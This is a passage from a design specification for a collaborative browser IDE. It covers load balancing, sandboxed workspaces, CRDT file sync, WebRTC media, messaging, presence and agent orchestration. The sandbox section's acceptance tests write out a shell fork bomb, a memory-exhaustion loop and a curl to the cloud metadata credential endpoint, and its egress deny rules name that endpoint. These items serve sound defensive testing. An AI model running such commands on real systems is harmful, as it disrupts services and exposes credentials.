* **SDR-04.4 (Adaptive Overload Manager):** Envoy's `overload_manager` monitors heap usage (`shrink_heap` at 80%, `stop_accepting_connections` at 90%), preventing OOM crashes under DDoS or benchmark overshoot.
* **SDR-04.5 (NAT-Resilient Keep-Alives):** WebSocket idle timeout = 300s; application binary PING/PONG heartbeat every 25s; Linux TCP keep-alive probes (`tcp_keepalive_time=60`, `tcp_keepalive_intvl=15`, `tcp_keepalive_probes=4`) prevent carrier/campus NAT middleboxes from silently black-holing idle developer sockets.

### 3. Step-by-Step Implementation Plan
1. Configure `deploy/helm/collabide/templates/envoy-service.yaml` with `aws-load-balancer-type: external`, `aws-load-balancer-nlb-target-type: ip`, and `aws-load-balancer-cross-zone-load-balancing-enabled: "true"`.
2. Add Envoy `connection_limit`, `local_ratelimit`, and `overload_manager` filters in `deploy/envoy/envoy.yaml`.
3. Apply C100K sysctl tuning (`NFR-60`) via EKS Launch Template userdata to both Envoy and Realtime nodegroups.

### 4. Acceptance Criteria
* [ ] **AC-04.1:** NLB + 4 Envoy pods sustain 100,000 concurrent TLS 1.3 WebSocket tunnels with 0 dropped packets and < 65% Envoy CPU utilization.
* [ ] **AC-04.2:** A synthetic 8,000 conn/sec spike triggers Envoy token-bucket throttling with `503 + Retry-After` while existing 90,000 sessions remain unaffected (< 5ms P99 latency delta).
* [ ] **AC-04.3:** Idle browser tabs left open for 10 minutes stay connected behind NAT without spurious drops.

### 5. Failure Modes & Edge Cases
* *University Shared NAT IP:* Hundreds of students in a lab share one public IPv4 address. Mitigation: rate-limit authenticated WebSocket upgrades by `(userId)` post-ticket verification and apply relaxed NAT-campus per-IP burst limits (configurable CIDR whitelist) for lab evaluations.

---

```
================================================================================
SDR-05: Off-Hot-Path Multi-Tier Workspace Sandbox (Docker/gVisor + Firecracker)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Executing developer builds (`npm install`, `cargo build`, `gcc`), LSP indexers (`tsserver`, `pyright`), Chromium CDP, and autonomous CLI agents (`claude`, `agy`) anywhere near the Realtime CRDT pods causes immediate event-loop starvation and catastrophic multi-tenant security risk (arbitrary untrusted code execution + prompt-injection RCE). Standard Docker containers share the host Linux kernel, leaving them vulnerable to container-escape CVEs (`DirtyPipe`, `io_uring`, `netfilter` exploits) under hostile AI workloads.

### 2. Granular Architectural Breakdown
* **SDR-05.1 (Strict Compute Plane Decoupling):** All terminals, LSPs, DAPs, compilers, Git operations, MCP stdio servers, and CLI agents run inside a dedicated **Per-Workspace Isolated Sandbox** completely separated from the Realtime Pod cluster.
* **SDR-05.2 (Dual-Driver Isolation Architecture):**
  - **Driver A — Profile A Demo (`docker_gvisor`):** Runs hardened rootless containers via **gVisor (`runsc`)** user-space kernel (falling back to strict seccomp-bpf + AppArmor + `--cap-drop=ALL` + `--security-opt=no-new-privileges` + inner `bwrap` namespaces if host lacks gVisor).
  - **Driver B — Profile B Production/Enterprise (`firecracker_microvm`):** Runs **AWS Firecracker MicroVMs** (via KVM hypervisor + dedicated minimal Linux 6.1+ guest kernel + virtio-net + virtio-blk + `vsock`). Provides true hardware-level isolation with zero shared kernel attack surface.
* **SDR-05.3 (MicroVM Warm Pool & Instant Snapshot Hibernate):**
  - Maintain a pre-booted **Warm Pool** of idle base microVMs (pre-loaded with Node.js 22, Python 3.12, Git, Ripgrep, `tsserver`, `pyright`, `claude` CLI, `agy` CLI, and `collab-agentd`) so claiming a fresh workspace takes **< 50ms**.
  - On workspace attach, mount the project's Copy-on-Write (CoW) thin volume (`dm-thin` / `overlayfs` / ZFS) synced from S3/R2 object storage.
  - After 15 minutes of zero active collaborators and zero active scheduled/background agent jobs, **auto-hibernate** the workspace (pause MicroVM memory snapshot or tar-zstd workspace delta to S3/R2), dropping idle compute cost to \$0.00/hr and resuming in < 250ms (Firecracker memory restore) or < 1.5s (cold volume rehydrate).
* **SDR-05.4 (Strict Resource & Network Jails — cgroup v2 + eBPF):**
  - Hard per-sandbox defaults (configurable per tier): **2 vCPU** (Profile A demo: 1 vCPU), **2 GB RAM** (demo: 1 GB; OOMKill isolated inside sandbox), **256 max PIDs** (blocks fork bombs), **10 GB disk quota** (XFS/overlayfs quota), **100 MB/s disk I/O throttle**.
  - Egress firewall blocks ALL RFC1918 private subnets (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), link-local cloud metadata (`169.254.169.254/32`), and Kubernetes API server IPs, permitting outbound traffic **only** via the **Ghost-Key Egress Proxy** (`169.254.170.2:8443`, `SDR-12`).
* **SDR-05.5 (Judge0 Fast-Path Preservation):** For lightweight single-file algorithmic execution (Phase 1 `FR-27`–`FR-30` C/C++/Java/Python snippets when no full workspace container is booted), retain the asynchronous **BullMQ -> Judge0 / Sandbox Fast-Path** so instant "Run Snippet" latency remains < 500ms.

### 3. Step-by-Step Implementation Plan
1. Build golden base workspace rootfs/Docker image (`deploy/sandbox-image/Dockerfile`) bundling `node`, `python3`, `gcc`, `g++`, `git`, `ripgrep`, `tmux`, `bubblewrap`, `typescript-language-server`, `pyright`, `clangd`, `collab-agentd`, `vfs-crdt-bridge`, and optional unmodified `claude` + `agy` CLI binaries.
2. Implement `collab-ide/modules/sandbox-orchestrator/` with `SandboxProvider` interface (`DockerGVisorDriver`, `FirecrackerDriver`), warm-pool manager, idle reaper, and S3/R2 snapshot sync.
3. Configure host iptables/eBPF egress rules rejecting `169.254.169.254` and non-proxy private CIDRs.

### 4. Acceptance Criteria
* [ ] **AC-05.1:** Executing `:(){ :|:& };:` (fork bomb) or `while(1){ malloc(1e7); }` inside the workspace terminal terminates safely inside the sandbox within 5s with **< 1ms impact** on Realtime CRDT sync latency.
* [ ] **AC-05.2:** Executing `curl http://169.254.169.254/latest/meta-data/` or scanning internal pod IPs from inside a workspace returns immediate `ECONNREFUSED` / timeout.
* [ ] **AC-05.3:** Claiming a workspace from the Warm Pool attaches PTY + LSP + filesystem in **< 300ms** (Profile A) / **< 150ms** (Profile B Firecracker).
* [ ] **AC-05.4:** Idle workspace auto-hibernates after 15 minutes, frees 100% of compute RAM, and restores intact filesystem + git state upon collaborator return.

### 5. Failure Modes & Edge Cases
* *OOM During `npm install` or Heavy Build:* Inside-sandbox OOM killer kills only the offending child build process while `collab-agentd` (protected via `oom_score_adj = -500`) stays alive and surfaces a structured "Workspace Memory Limit Reached" diagnostic banner in the IDE.

---

```
================================================================================
SDR-06: Bi-Directional CRDT-to-POSIX Workspace Sync Bridge (vfs-crdt-bridge)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
A Browser-Native Collaborative Agentic IDE has **two competing sources of truth** for project files:
1. **Human Collaborators** editing concurrently in Monaco via **Yjs CRDT** (`Y.Text` per open file, residing in the Owner Realtime Pod's memory).
2. **Linux Sandbox Processes** (`claude` CLI, `agy` CLI, `git checkout`, `prettier`, `npm init`, compiler codegen) writing raw byte streams directly to the POSIX filesystem (`/workspace/{roomId}/...`).

If a naive file watcher simply overwrites the entire `Y.Text` (`yText.delete(0, len); yText.insert(0, newDiskContent)`) whenever `claude` edits a file, every collaborator's cursor jumps to line 1, concurrent human edits are silently destroyed, Yjs tombstone history explodes, and flushing the Yjs change back to disk triggers an **infinite ping-pong feedback loop**.

### 2. Granular Architectural Breakdown
* **SDR-06.1 (Sandbox-Side Bridge Daemon `vfs-crdt-bridge`):** Connects as a privileged internal virtual peer (`clientRole: "SandboxBridge"`) to the workspace's Owner Realtime Pod over an internal mTLS/vsock binary channel.
* **SDR-06.2 (CRDT -> POSIX Flush Path):**
  - When humans edit an open file in Yjs, `vfs-crdt-bridge` receives binary Yjs deltas, applies them to its local mirror `Y.Doc`, debounces disk flushes by **30ms** (max wait 100ms), computes `sha256(content)`, records `(filePath, sha256, timestamp)` in an **Echo Suppression LRU Ring**, and performs an **atomic POSIX write** (`write` to `.collabide.tmp.<rand>` + `rename()` onto target file) so compilers/LSP/agents never observe half-written truncated files.
* **SDR-06.3 (POSIX -> CRDT Minimal Diff Reconciliation Path):**
  - Linux `inotify` (with `IN_CLOSE_WRITE | IN_MOVED_TO | IN_CREATE | IN_DELETE` and `.gitignore`/`.git`/`node_modules` watch exclusions) detects external disk mutations from `claude`, `agy`, `git`, or terminal commands.
  - Before generating CRDT ops, `vfs-crdt-bridge` computes `sha256(diskBytes)` and checks the **Echo Suppression LRU Ring**. If the hash matches the last CRDT-flushed content, the event is **silently ignored** (100% eliminating infinite sync loops).
  - If content genuinely changed on disk (e.g., `claude` refactored lines 40–65), the daemon computes a **minimal character/line diff** (Patience/Myers diff via `fast-diff` / Rust `similar` crate) between `yText.toString()` and `diskString`, wraps ONLY the minimal `delete` + `insert` deltas inside a single atomic `yDoc.transact(..., "sandbox:disk_mutation")` transaction attributed to the originating process/agent (`agent:claude`, `agent:agy`, `git`, or `terminal`).
* **SDR-06.4 (Structural Tree Sync via `Y.Map` Directory Index):** File creations, renames, and deletions update the workspace's shared `Y.Map("vfs_index")` metadata tree and trigger lazy file-tree invalidation events (`NFR-56`), keeping all collaborators' File Explorers synchronized within < 100ms.
* **SDR-06.5 (Binary & Large-File Guard):** Files exceeding 5MB or containing null-byte binary signatures (`.png`, `.wasm`, `.pdf`, `.zip`) bypass `Y.Text` CRDT entirely and sync solely via content-addressed metadata hashes (`sha256`, `size`, `mtime`) served on demand over HTTP range requests.

### 3. Step-by-Step Implementation Plan
1. Implement `sandbox-daemon/src/vfs-crdt-bridge/` (Rust or Node.js native addon using `chokidar`/`inotify` + `fast-diff` + `yjs`).
2. Add atomic write-temp-rename helper preserving original POSIX file mode bits (`chmod`) so executable scripts (`*.sh`) never lose `+x`.
3. Add internal authenticated bridge protocol between Owner Realtime Pod and Workspace Sandbox (`origin` tagging so Monaco renders live colored "Agent Editing" ghost carets when `claude` or `agy` modifies lines!).
4. Add unit/fuzz tests simulating simultaneous random human edits + external `sed`/`git checkout`/agent edits confirming deterministic byte-for-byte convergence.

### 4. Acceptance Criteria
* [ ] **AC-06.1:** While User A types on line 10 and `claude` CLI edits lines 80–120 on disk, zero characters from User A are lost, User A's cursor does not jump, and both edits converge identically on disk and across all browsers within < 100ms.
* [ ] **AC-06.2:** Running `prettier --write .` on 200 files produces **0 infinite echo loops** (verified by transaction count = 1 per modified file).
* [ ] **AC-06.3:** Writing a 25MB binary artifact (`bundle.wasm`) into the workspace does NOT load it into Yjs RAM or stall editor typing.
* [ ] **AC-06.4:** Running `git checkout -b feature-x` updates open Monaco tabs and File Explorer across all collaborators within < 250ms.

### 5. Failure Modes & Edge Cases
* *Mass Directory Mutation (`npm install` creating 30,000 files):* `node_modules`, `.git/objects`, `target/`, `dist/`, `.venv/` are strictly excluded from `inotify` recursive watches and `Y.Text` mirroring; they are served lazily via on-demand directory read RPC (`NFR-56`), preventing Linux `fs.inotify.max_user_watches` exhaustion.

---

```
================================================================================
SDR-07: Cascaded WebRTC SFU, Simulcast/SVC, GCC & SFrame/MLS E2EE (Meet/Discord Grade)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Phase 1 (`socket/voice.js`, `useVoiceRoom.js`) implemented a peer-to-peer **Full Mesh** WebRTC voice topology. In a mesh of $N$ participants, each browser encodes and uploads $N-1$ separate encrypted media streams ($N(N-1)$ total connections). While workable for 2–4 students, mesh collapses above 6 participants (especially when adding webcam video and 1080p 30fps IDE screen sharing): client upload bandwidth saturates, laptop fans spin to 100% CPU, and campus symmetric NATs multiply TURN relay costs quadratically. To match **Google Meet** and **Discord** communication quality, CollabIDE Phase 2 migrates to a **Selective Forwarding Unit (SFU)** architecture.

### 2. Granular Architectural Breakdown
* **SDR-07.1 (Self-Hosted SFU Media Engine — LiveKit / MediaSoup):**
  - Every publishing client sends **one** uplink RTP connection to the SFU (`O(1)` client upload).
  - The SFU inspects RTP headers (SSRC, RID, spatial/temporal layer ID, audio level header extension `RFC 6464`) and selectively forwards packets to subscribed peers without expensive server-side transcoding.
* **SDR-07.2 (Adaptive Bitrate — Simulcast, AV1/VP9 SVC & Google Congestion Control):**
  - **Audio:** Opus codec (48kHz stereo/mono, 24–64 kbps), **DTX (Discontinuous Transmission)** suppressing packets during silence (~60% bandwidth savings), **In-Band FEC** + **RED (Redundant Audio Data)** recovering up to 15% packet loss, and RNNoise/Krisp-style WASM AI background noise suppression in the browser AudioWorklet.
  - **Webcam Video:** **3-Layer Simulcast** (`q`: 180p @ 150kbps, `h`: 360p @ 500kbps, `f`: 720p @ 1.5Mbps) or **VP9/AV1 SVC (`L3T3`)**; SFU dynamically steps down layers per receiver based on **GCC (Google Congestion Control)** driven by **TWCC (Transport-Wide Congestion Control)** RTCP feedback and client viewport tile size (`Dynacast` — pauses unviewed Simulcast layers to save publisher CPU/upload).
  - **Code Screen Sharing:** Dedicated high-sharpness content track (`contentHint = "detail"`, 1080p @ 15–30fps, VP9/AV1 screen-content coding tools) so 12px monospace code text remains crystal-clear without chroma blur.
* **SDR-07.3 (Dominant Speaker & Last-N Forwarding — Meet/Discord Pattern):**
  - In large rooms (e.g., 50–500 students in a live lecture or coding workshop), the SFU forwards audio **only for the top-3 active speakers** (determined via RTP audio-level header extensions without decrypting audio) and subscribes clients only to currently visible video tiles (Last-N pagination), capping client downlink under 2 Mbps regardless of room size.
* **SDR-07.4 (Zero-Trust Media E2EE — SFrame + MLS/DAVE Key Management):**
  - Mandatory transport encryption via **DTLS-SRTP** (`NFR-29`) on all hops.
  - Optional **Zero-Trust Private Room E2EE Mode** (inspired by Google Meet **SFrame** & Discord **DAVE**): browsers encrypt encoded audio/video frames using **SFrame (AES-GCM-128)** inside **WebRTC Encoded Transform (Insertable Streams)** Worker before RTP packetization. Group media keys ratchet via **MLS (Messaging Layer Security, RFC 9420)** ($O(\log N)$ tree updates on member join/leave), guaranteeing forward secrecy and post-compromise security so even a compromised SFU server **cannot decrypt media payloads**.
* **SDR-07.5 (Firewall-Proof NAT Traversal & Multi-Region SFU Cascading):**
  - Deploy self-hosted **Coturn** with ephemeral HMAC-SHA1 credentials (1-hour TTL, `NFR-30`) supporting UDP 3478 AND **TURN over TLS on TCP port 443** (crucial for strict university/corporate firewalls that drop UDP).
  - Under Profile B (`ENTERPRISE`), large geo-distributed rooms cascade media across regional SFU nodes (e.g., `eu-central`, `ap-south`, `us-east`) over private cloud backbone links so each peer connects to its lowest-RTT edge SFU.

### 3. Step-by-Step Implementation Plan
1. Deploy LiveKit Server (open-source Apache 2.0, Go/Pion WebRTC, built-in Simulcast/SVC/Dynacast/E2EE SDK) or MediaSoup worker fleet in `deploy/docker-compose.demo.yml` and `deploy/helm/collabide/templates/sfu.yaml`.
2. Add Control Plane media token endpoint (`POST /api/rooms/:id/media-token`) enforcing Room Leader voice/video/screen-share permissions (`FR-45`–`FR-53`, `FR-68`, `FR-69`).
3. Upgrade `frontend/src/hooks/useVoiceRoom.js` to support SFU audio + optional video + high-detail screen sharing, AudioWorklet noise suppression, active-speaker glow indicators, and SFrame E2EE Worker toggle.
4. Keep `NFR-31` strictly enforced: zero server-side media recording or disk storage unless explicitly authorized in a separate opted-in workflow.

### 4. Acceptance Criteria
* [ ] **AC-07.1:** A room with 25 simultaneous audio participants consumes < 80 kbps upload per client (vs. > 1.2 Mbps in Phase 1 mesh) and maintains end-to-end audio latency **< 150ms**.
* [ ] **AC-07.2:** Artificially throttling a receiver to 300 kbps causes the SFU via GCC to downgrade that receiver to the 180p Simulcast layer within 2 seconds without degrading 720p quality for fiber receivers.
* [ ] **AC-07.3:** With SFrame E2EE enabled, packet captures on the SFU server show intact RTP routing headers and opaque ciphertext payloads (unplayable without MLS epoch key).
* [ ] **AC-07.4:** Behind a UDP-blocked firewall, client automatically falls back to TURN/TLS:443 and establishes clear audio within 3 seconds.

### 5. Failure Modes & Edge Cases
* *Browser Without WebRTC Encoded Transform Support:* If a room requires mandatory SFrame E2EE, clients lacking `RTCRtpScriptTransform` / Insertable Streams are gracefully blocked with an explicit browser upgrade prompt rather than silently downgrading to non-E2EE.

---

```
================================================================================
SDR-08: Hyperscale Messaging, Partitioned Store, Request Coalescing & 4-State Receipts
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Phase 1 (`FR-34`–`FR-36`) implemented basic ephemeral chat without durable history, threads, or delivery receipts. At 100,000 concurrent users across coding rooms, classrooms, and multi-agent swarm channels, naive MongoDB `messages.find({ roomId }).sort({ createdAt: -1 })` fails in three classic ways proven by **Discord** and **WhatsApp**:
1. **Unbounded Hot Partitions:** A popular classroom/monorepo room accumulating millions of chat + code-review + agent-log entries degrades B-tree index locality and creates massive disk compactions.
2. **Cache Stampede ("Thundering Herd" Reads):** When 1,000 students join a lecture room simultaneously and every client requests the last 50 messages or cold Yjs snapshot, 1,000 duplicate read queries slam the database at the same millisecond.
3. **Silent Message Loss & Duplicates:** Mobile/Wi-Fi drops during sends create duplicate messages on retry or lost messages for offline users.

### 2. Granular Architectural Breakdown
* **SDR-08.1 (64-Bit Monotonic Snowflake IDs — Discord/Twitter Pattern):** Every chat message, inline code-review comment, artifact comment, and agent trajectory event receives a lock-free, globally unique, chronologically k-sortable 64-bit integer ID (`Snowflake`):
  ```text
  | 1 bit (0) | 41 bits (ms since 2026-01-01 epoch) | 10 bits (workerId) | 12 bits (sequence 0..4095/ms) |
  ```
  - Supports 4,096 unique IDs/ms per worker (~4.19M IDs/sec/worker) with zero database round-trip coordination and natural range pagination (`?before=<snowflake>&limit=50`).
* **SDR-08.2 (Time-Bucketed Partitioning — Discord ScyllaDB Pattern):**
  - **Profile A (MongoDB):** Composite shard/index key `{ roomId: 1, bucket: -1, messageId: -1 }` where `bucket = Math.floor(timestampMs / (10 * 86400 * 1000))` (10-day fixed buckets). Keeps every partition bounded in size.
  - **Profile B (ScyllaDB Adapter — Optional Scale Upgrade):** CQL table with `PRIMARY KEY ((room_id, bucket), message_id) WITH CLUSTERING ORDER BY (message_id DESC)`. Eliminates JVM GC pauses and sustains sub-5ms P99 reads at millions of writes/sec.
* **SDR-08.3 (Singleflight Request Coalescing — Discord Rust Data Service Pattern):**
  - Wrap all cold-read endpoints (`GET /history`, `loadColdYjsSnapshot`, `getRoomMetadata`, `getArtifactContent`) in an in-memory **Request Coalescer** (`Map<cacheKey, Promise<Buffer>>`).
  - If 500 concurrent requests arrive for `room:ws_99:page:latest`, only **1** database query executes; all 499 waiting callers attach to the same in-flight Promise and share the serialized response buffer, collapsing database load by $O(N) \to O(1)$ during join spikes.
* **SDR-08.4 (WhatsApp 4-State Store-and-Forward Delivery Pipeline):**
  - Clients attach a UUIDv7 `clientMsgId` (idempotency key, deduplicated in Redis `SETNX` for 5 minutes so retries never duplicate messages).
  - Canonical 4-state receipt transitions:
    1. `SENDING` (optimistic local UI).
    2. `SERVER_ACK` (`✓`): Durable append confirmed in message store + Snowflake ID assigned.
    3. `DELIVERED` (`✓✓`): Active recipients' clients ACK Snowflake watermark; offline users retain an unread high-water-mark pointer in Read-States (`SDR-09`) and pull exact delta (`messageId > lastSyncedSnowflake`) on reconnect.
    4. `READ` (highlighted `✓✓`): Recipient advances viewport past Snowflake ID (batched every 2s to avoid ACK floods).
* **SDR-08.5 (Optional Zero-Trust E2EE Room Chat — Signal Sender Keys):**
  - For confidential enterprise/exam rooms opting into E2EE chat, clients derive symmetric **Sender Keys** (Signal Protocol group design, $O(1)$ encryption per message regardless of room size) distributed over pairwise authenticated channels (X3DH / Noise-inspired handshake), so the backend persists only opaque AES-256-GCM ciphertext blobs while still indexing Snowflake ordering and delivery receipts.

### 3. Step-by-Step Implementation Plan
1. Implement `collab-ide/utils/snowflake.js` (BigInt 64-bit Snowflake generator with clock-regression guard).
2. Implement `collab-ide/services/requestCoalescer.js` (Singleflight in-flight Promise deduplicator + bounded LRU hot page cache of 256MB/pod).
3. Implement `collab-ide/modules/messaging/` supporting pluggable `MongoBucketMessageStore` (Profile A) and `ScyllaMessageStore` (Profile B), 4-state receipts, threaded replies, code-snippet line anchors (`filePath:startLine-endLine`), and emoji reactions.
4. Build WhatsApp/Discord-style catch-up sync handler (`Channel 0x03`) syncing only messages where `messageId > clientLastSnowflake`.

### 4. Acceptance Criteria
* [ ] **AC-08.1:** 500 simultaneous joins to a cold room execute **exactly 1** database query for message history and **exactly 1** query for the Yjs snapshot (verified via DB profiler / Prometheus `collab_coalesced_requests_total`).
* [ ] **AC-08.2:** Retrying the exact same `clientMsgId` 10 times under simulated 30% packet loss stores **exactly 1** message with deterministic Snowflake ordering.
* [ ] **AC-08.3:** A room with 5,000,000 seeded messages serves latest-50 pagination in **< 15ms P99** with constant partition scan size.
* [ ] **AC-08.4:** Offline user reconnecting after 200 missed messages receives all 200 messages in order and transitions `SERVER_ACK -> DELIVERED -> READ` cleanly.

### 5. Failure Modes & Edge Cases
* *Clock Backward Drift on Worker VM:* Snowflake generator detects `now < lastTimestamp`; if drift <= 5ms it spins/waits; if > 5ms it refuses generation and increments a Prometheus alert rather than emitting colliding IDs.

---

```
================================================================================
SDR-09: Sharded Presence, Read-States & Awareness Fan-Out Hierarchy
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Presence ("Online / Idle / Editing `app.ts` / Running `claude` / In Voice") and live cursor awareness are the highest-volume ephemeral traffic in collaborative IDEs. Naive broadcast-on-change produces $O(M^2)$ fan-out in large rooms (100 users moving cursors at 30 Hz = 300,000 frames/sec in a single room!) and saturates Redis if presence updates are globally mirrored across all pods.

### 2. Granular Architectural Breakdown
* **SDR-09.1 (Two-Tier Presence Architecture — Discord Pattern):**
  - **Tier 1 (Room-Local Ephemeral Awareness — Hot RAM):** Cursor positions, text selections, active tab, scroll-follow viewport, typing indicators, and live agent-editing ghost carets live strictly inside the Owner Realtime Pod's RAM. Throttled to **10–15 Hz** per sender, aggregated into a **50ms batch frame** for rooms with > 10 users, and **never persisted** or sent to Redis.
  - **Tier 2 (Global Workspace/Dashboard Presence — Off-Hot-Path Redis Shards):** Online/Idle/DND/Offline status + room online counts stored as Redis TTL hashes (`HSET presence:ws:{wsId} {userId} {statusPayload}`, heartbeat TTL 45s) partitioned across Redis Cluster hash slots by `{wsId}`.
* **SDR-09.2 (Compact Read-State Bitset/Hash Store — Discord Read States Pattern):**
  - Per-user unread pointers (`(userId, roomId) -> { lastReadSnowflake, mentionCount }`) cached in Redis Hash (`readstate:{userId}`) and batch-flushed asynchronously to MongoDB every 30s. Avoids writing to MongoDB every time a user scrolls chat.
* **SDR-09.3 (Large-Room Adaptive Awareness Decay):**
  - `1–15` users in room: Full 15 Hz cursor + selection broadcast.
  - `16–50` users in room: Auto-step down to 5 Hz batched cursor ticks; only `Editor` + `Room Leader` cursors broadcast (Viewer cursors suppressed).
  - `> 50` users (Lecture / Mega-Room): Only active `Editor` / Presenter cursors + active voice speaker IDs broadcast; eliminates $O(N^2)$ storm completely.
* **SDR-09.4 (Lazy Presence Subscription):** Dashboard views subscribe only to visible workspace IDs in the user's current viewport (Discord Lazy Guilds pattern) rather than pushing global online events for every workspace the user has ever joined.

### 3. Step-by-Step Implementation Plan
1. Implement `collab-ide/modules/presence/awarenessBatcher.js` with room-size adaptive tick rate and slow-socket backpressure drop (`bufferedAmount > 65536`, `NFR-58`).
2. Implement `collab-ide/modules/presence/readStateService.js` backed by Redis hashes + 30s MongoDB bulk flush.
3. Update `DashboardView.jsx` to request scoped presence subscriptions for visible workspace cards.

### 4. Acceptance Criteria
* [ ] **AC-09.1:** A room with 200 concurrent users (5 Editors + 195 Viewers) produces < 200 awareness frames/sec outbound per user instead of > 40,000 frames/sec.
* [ ] **AC-09.2:** Dashboard unread mention counts stay accurate across browser refreshes with < 1 MongoDB write per 30s per active user.

### 5. Failure Modes & Edge Cases
* *Abrupt Tab Crash (No Clean Disconnect):* Heartbeat TTL expiry (45s) automatically transitions user presence to `Offline` and triggers `Y.Awareness` stale-client cleanup within 10s on the Owner Pod.

---

```
================================================================================
SDR-10: Split Extension Host & Multiplexed Binary Protocol Bus (LSP / DAP / ACP)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
A true VS Code-class browser IDE cannot hardcode every language parser, debugger, linter, formatter, and theme into the React bundle, nor can it open 15 separate TCP/WebSocket connections per browser tab (browsers cap concurrent HTTP/1.1 connections per origin, and 100k users × 10 sockets = 1,000,000 sockets!). Furthermore, untrusted extensions running on the browser's main UI thread can freeze rendering or steal session tokens from memory.

### 2. Granular Architectural Breakdown
* **SDR-10.1 (Single Multiplexed Binary Connection per Workspace):**
  - All real-time IDE streams multiplex over **two cleanly separated WebSocket tunnels** (keeping the 100k Realtime CRDT hot path completely isolated from heavy Workspace Sandbox I/O!):
    1. **Realtime Sync Tunnel (`/ws/v3?roomId=X` -> Envoy Ring-Hash -> Owner Realtime Pod):** Carries Channel `0x01` (Yjs CRDT), `0x02` (Awareness/Cursors), `0x03` (Chat/Receipts/Comments), `0x09` (Governance/RBAC/Artifacts Sync).
    2. **Workspace Compute Tunnel (`/sandbox/v3?roomId=X` -> Sandbox Gateway -> Dedicated Workspace Sandbox):** Carries Channel `0x04` (Multi-Tab PTY Streams), `0x05` (LSP JSON-RPC 2.0), `0x06` (DAP JSON-RPC 2.0), `0x07` (Unified Agent / ACP / `stream-json` Events), `0x08` (Chromium CDP & Live Browser Stream), `0x0A` (Remote Extension Host RPC & VFS/Git/Ripgrep RPC).
  - *Why two tunnels instead of one?* During the 100k concurrency benchmark (`Profile B`), Realtime Pods stay ultra-lean (~180KB/socket) and NEVER proxy megabytes of terminal output, LSP indexes, or browser frames!
* **SDR-10.2 (Split Extension Host Architecture — VS Code Remote Pattern):**
  - **Browser Web Worker Extension Host:** Runs pure JS/WASM web extensions (themes, keymaps, snippets, lightweight linters) in a dedicated sandboxed `Worker` (`postMessage` structured-clone RPC) with **zero DOM / `window` / access-token access**.
  - **Remote Sandbox Node.js Extension Host:** Runs inside the isolated Workspace Sandbox container/MicroVM, hosting full VS Code-compatible extensions installed from **Eclipse OpenVSX** (e.g., Python, Rust-Analyzer, ESLint, Prettier, GitLens-equivalents) with direct POSIX filesystem and child-process access, communicating UI contributions (TreeViews, WebViews, CodeLenses, Diagnostics, StatusBar items) back to Monaco over Channel `0x0A`.
* **SDR-10.3 (Virtual File System — `FileSystemProvider` Abstraction):**
  - Client IDE addresses all resources via unified URIs: `workspace:///{path}` (live CRDT + sandbox POSIX), `git:///{ref}/{path}` (historical diffs), `artifact:///{id}` (Antigravity structured artifacts), `worktree:///{agentId}/{path}` (subagent isolated branch preview).
* **SDR-10.4 (Protocol Multiplexers for LSP & DAP):**
  - Inside the sandbox, `collab-lsp-mux` lazily starts language servers on first file open of each extension (`.ts/.tsx -> typescript-language-server`, `.py -> pyright`, `.c/.cpp -> clangd`, `.rs -> rust-analyzer`, `.go -> gopls`), translates `workspace:///` URIs to `/workspace/{roomId}/`, and shuts down idle language servers after 10 minutes of zero open tabs of that language to conserve sandbox RAM.
  - `collab-dap-mux` orchestrates Debug Adapters (`js-debug`, `debugpy`, `codelldb`, `delve`) over Channel `0x06` (`FR-65`).

### 3. Step-by-Step Implementation Plan
1. Define binary frame envelope library in `shared/protocol/muxFrame.js` (`[1B channelId][4B streamId][4B payloadLen][N bytes payload]`).
2. Implement browser Web Worker extension host (`frontend/src/ide/extensionHost/webWorkerHost.js`) + Monaco language client bridge (`monaco-languageclient` over Channel `0x05`).
3. Implement sandbox-side `sandbox-daemon/src/protocol-mux/` routing Channels `0x04`–`0x0A` to PTY manager, LSP mux, DAP mux, OpenVSX Remote Extension Host, and `collab-agentd`.

### 4. Acceptance Criteria
* [ ] **AC-10.1:** Browser opens at most **2 WebSocket connections** per workspace regardless of whether 5 terminals, 3 language servers, 1 debugger, 2 CLI agents, and 1 browser subagent are active simultaneously.
* [ ] **AC-10.2:** An infinite loop inside a Web Worker extension does not drop Monaco editor frame rate below 60 FPS and can be killed cleanly from the Extension Monitor.
* [ ] **AC-10.3:** Installing an OpenVSX extension (e.g., an icon theme or ESLint extension) activates cleanly in the appropriate host without reloading the browser tab.

### 5. Failure Modes & Edge Cases
* *Runaway Language Server (`rust-analyzer` / `tsserver` memory spike):* `collab-lsp-mux` monitors child RSS via `/proc/{pid}/statm`; if an LSP exceeds 50% of sandbox RAM, it gracefully restarts the LSP process and notifies the UI status bar without killing the sandbox or terminals.

---

```
================================================================================
SDR-11: Unified Agent Orchestration Daemon (collab-agentd: Native + claude + agy)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Supporting **all three** agent runtimes inside a single browser IDE — (1) CollabIDE's Open-Source Native Antigravity-Parity Agent Core, (2) Anthropic's unmodified `claude` CLI (Claude Code), and (3) Google's unmodified `agy` CLI (Antigravity CLI) — without building three incompatible frontend UIs requires a clean, protocol-normalized **Agent Orchestration Plane** inside every workspace sandbox.

### 2. Granular Architectural Breakdown
* **SDR-11.1 (`collab-agentd` Supervisor Process):** Runs inside each Workspace Sandbox (protected from OOM kill) managing concurrent agent sessions, subagents, swarms, workflows, lifecycle hooks, MCP server lifecycles, checkpoints, and transcript persistence (`.collabide/sessions/{conversationId}/transcript.jsonl`).
* **SDR-11.2 (Pluggable Runtime Adapters — Unified Agent Event Schema):**
  `collab-agentd` normalizes all runtimes onto a single canonical event stream transmitted over Channel `0x07`:
  1. **`ClaudeCliAdapter`:**
     - **Interactive Mode:** Spawns unmodified `claude` inside a managed `node-pty` (Channel `0x04`) while simultaneously watching `~/.claude/projects/` session transcripts + `vfs-crdt-bridge` file diffs to mirror activity in Mission Control.
     - **Headless Native-UI Mode:** Spawns `claude -p --input-format stream-json --output-format stream-json --include-partial-messages --resume <sessionId>` (or via an **ACP JSON-RPC 2.0** stdio adapter). Translates `text_delta`, `thinking_delta`, `tool_use`, `tool_result`, permission prompts, and token/cost `result` frames into native CollabIDE chat bubbles, collapsible tool cards, inline Monaco diffs, and approval modals!
  2. **`AgyCliAdapter`:**
